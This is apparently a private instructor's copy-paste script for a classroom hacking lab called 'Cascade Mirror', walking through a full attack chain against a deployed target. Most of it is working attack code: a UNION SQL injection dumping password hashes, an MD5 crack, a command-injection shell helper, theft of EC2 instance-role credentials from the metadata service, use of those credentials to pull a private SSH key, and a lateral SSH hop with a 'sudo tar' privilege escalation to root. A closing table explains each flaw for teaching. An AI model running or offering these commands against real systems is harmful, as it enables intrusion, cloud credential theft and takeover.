# Cascade Mirror — live manual demo (copy-paste)

Run these against the **real deployed lab** to show the full chain by hand.
Every block is self-contained (full URL baked in — no variables to lose when you
open a new shell). For the hands-off version, just run **`bash exploit.sh`**.

> ⚠️ Private file — real target + flags. Git-ignored, not for the public repo.
> Authorized classroom demo only.

**Target facts**

| | |
|---|---|
| Site | `https://cdnjs-mirror.net` (origin `13.61.153.243`) |
| Public bucket | `cascade-mirror-assets-321a` |
| Private bucket | `cascade-mirror-private-321a` |
| EC2 role | `cascade-mirror-web-role-321a` |
| Internal host | ci-worker container `172.17.0.2` |

> **Heads-up about AWS creds.** You have a default AWS account configured, and it
> will hijack the `aws` commands below. Two rules: the *public* bucket steps use
> `--no-sign-request` (they ignore your creds); the *private* bucket step runs
> `unset AWS_PROFILE …` first so the **stolen** creds win. Both are already baked
> into the blocks — just paste them whole.

---

## 1. Recon — the app leaks its own S3 bucket

```bash
# hidden paths
curl -sk https://cdnjs-mirror.net/robots.txt | grep -i disallow

# CSS/JS are served from S3 — the homepage source reveals the bucket
curl -sk https://cdnjs-mirror.net/ | grep -oE '[a-z0-9-]+\.s3\.[a-z0-9-]+\.amazonaws\.com' | sort -u
```

## 2. Cloud — the bucket is public & listable; pull the leaked source

```bash
# anonymous — --no-sign-request means your own AWS creds are NOT used
aws s3 ls s3://cascade-mirror-assets-321a/ --recursive --no-sign-request

aws s3 cp s3://cascade-mirror-assets-321a/internal/cascade-mirror-1.8.2-src.zip /tmp/src.zip --no-sign-request
unzip -o /tmp/src.zip -d /tmp/src && echo "--- hints ---" && cat /tmp/src/notes.md /tmp/src/routes_excerpt.py
```

Reveals: string-built SQL in `/search`, a `ping` ops tool with `shell=True`, and
that staff accounts are `first.last`.

## 3. SQL injection — dump the staff table

```bash
# UNION needs 5 columns; we surface username + the MD5 password hash
curl -sk -G https://cdnjs-mirror.net/search --data-urlencode \
 "q=zzz%' UNION SELECT username,role,'staff','0',password_hash FROM staff-- -" \
 | grep -oE 'result-name[^>]*>[^<]+|[a-f0-9]{32}' | sed 's/.*>//'
```

→ `j.okafor` / `4ca7c5c27c2314eecc71f67501abb724`.

```bash
# crack the unsalted MD5
echo -n letmein123 | md5sum        # == the hash above  →  j.okafor : letmein123
```

## 4. Arm the RCE — log in, define the helper, and VERIFY it works

Paste this whole block once per shell. The last line must print `uid=33(www-data)`.
If it prints `[not logged in …]`, just re-run the block.

```bash
# one-line helper: run a command on the web box via the injection, print only its output
rce(){ curl -sk -b /tmp/cm.jar --data-urlencode "host=127.0.0.1; $*" https://cdnjs-mirror.net/admin/upstream \
 | python3 -c "import sys,re,html;s=sys.stdin.read();m=re.search(r'console-out\">(.*?)</pre>',s,re.S);t=html.unescape(m.group(1)) if m else '';print((t.split('mdev')[-1].split('ms',1)[-1].strip() if 'rtt' in t else t.strip()) or '[not logged in — re-run this block]')"; }

# log in as the admin we cracked (writes the session cookie)
curl -sk -c /tmp/cm.jar -o /dev/null -d "username=j.okafor&password=letmein123" https://cdnjs-mirror.net/login

rce id          # must show: uid=33(www-data) ...
```

## 5. User flag

```bash
rce 'cat /opt/cascade/user.txt'          # <-- USER FLAG
```

## 6. Cloud pivot — steal the instance-role creds (IMDSv1)

```bash
# look at the raw creds (optional, for the room)
rce 'curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/cascade-mirror-web-role-321a'
```

## 7. Use the stolen creds → read the private bucket (ONE block)

This unsets your default AWS profile so the stolen creds take effect, grabs the
creds, exports them, proves who you are, and pulls the internal SSH key — all at
once, so there's nothing to get out of order.

```bash
unset AWS_PROFILE AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
CREDS=$(rce 'curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/cascade-mirror-web-role-321a')
export AWS_ACCESS_KEY_ID=$(echo "$CREDS"     | python3 -c 'import sys,json;print(json.load(sys.stdin)["AccessKeyId"])')
export AWS_SECRET_ACCESS_KEY=$(echo "$CREDS" | python3 -c 'import sys,json;print(json.load(sys.stdin)["SecretAccessKey"])')
export AWS_SESSION_TOKEN=$(echo "$CREDS"     | python3 -c 'import sys,json;print(json.load(sys.stdin)["Token"])')
aws sts get-caller-identity                            # proves we're now the EC2 role
aws s3 ls s3://cascade-mirror-private-321a/ --recursive --region eu-north-1
aws s3 cp s3://cascade-mirror-private-321a/keys/ci-worker-deploy /tmp/ci-key --region eu-north-1
chmod 600 /tmp/ci-key && echo "key saved to /tmp/ci-key"
```

> If `aws sts get-caller-identity` still shows *your* account, the creds didn't
> export — re-paste the block (don't run the `aws s3` lines on their own).

## 8. Lateral move + privesc → root

The container is reachable only *from the web box*, so push the key onto the
foothold, SSH across, and abuse `sudo tar` (GTFOBins) for root — one block:

```bash
KB64=$(base64 -w0 /tmp/ci-key)
rce "echo $KB64 | base64 -d > /tmp/.ck && chmod 600 /tmp/.ck && \
 ssh -i /tmp/.ck -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@172.17.0.2 \
 \"sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='cat /root/root.txt'\"; \
 rm -f /tmp/.ck"
```

→ **ROOT FLAG** `TMLH{r00t_0n_ci_w0rker_privesc_complete}`.

*(Alternate privesc: the root cron runs world-writable `/opt/cascade/sync.sh`
every minute — append a command and wait ~60s.)*

---

## Recap (what to say to the room)

| Finding | Where | Why it's bad |
|---|---|---|
| Public S3 list + leaked source | `cascade-mirror-assets-321a` | hands attackers config, usernames, the attack map |
| SQL injection | `/search` | full DB read incl. password hashes |
| Weak password + fast hash | `j.okafor` / MD5 | cracked in milliseconds |
| Command injection | `/admin/upstream` | RCE as the web user |
| IMDSv1, over-scoped role | EC2 metadata | web RCE → cloud credentials → private bucket |
| Lateral + privesc | ci-worker | reused key + `sudo tar` / world-writable cron → root |

---

## Troubleshooting

- **`curl: (6) Could not resolve host: search`** — you used `$B` but it isn't set
  in this shell. These blocks use the full URL, so just paste them as-is.
- **`rce` prints `[not logged in …]`** — the login cookie expired or didn't save.
  Re-paste the step-4 block.
- **`aws … InvalidAccessKeyId` / wrong account** — your default AWS creds are in
  play. Use the step-7 block whole (it `unset`s them and exports the stolen ones).
  Public-bucket steps must keep `--no-sign-request`.
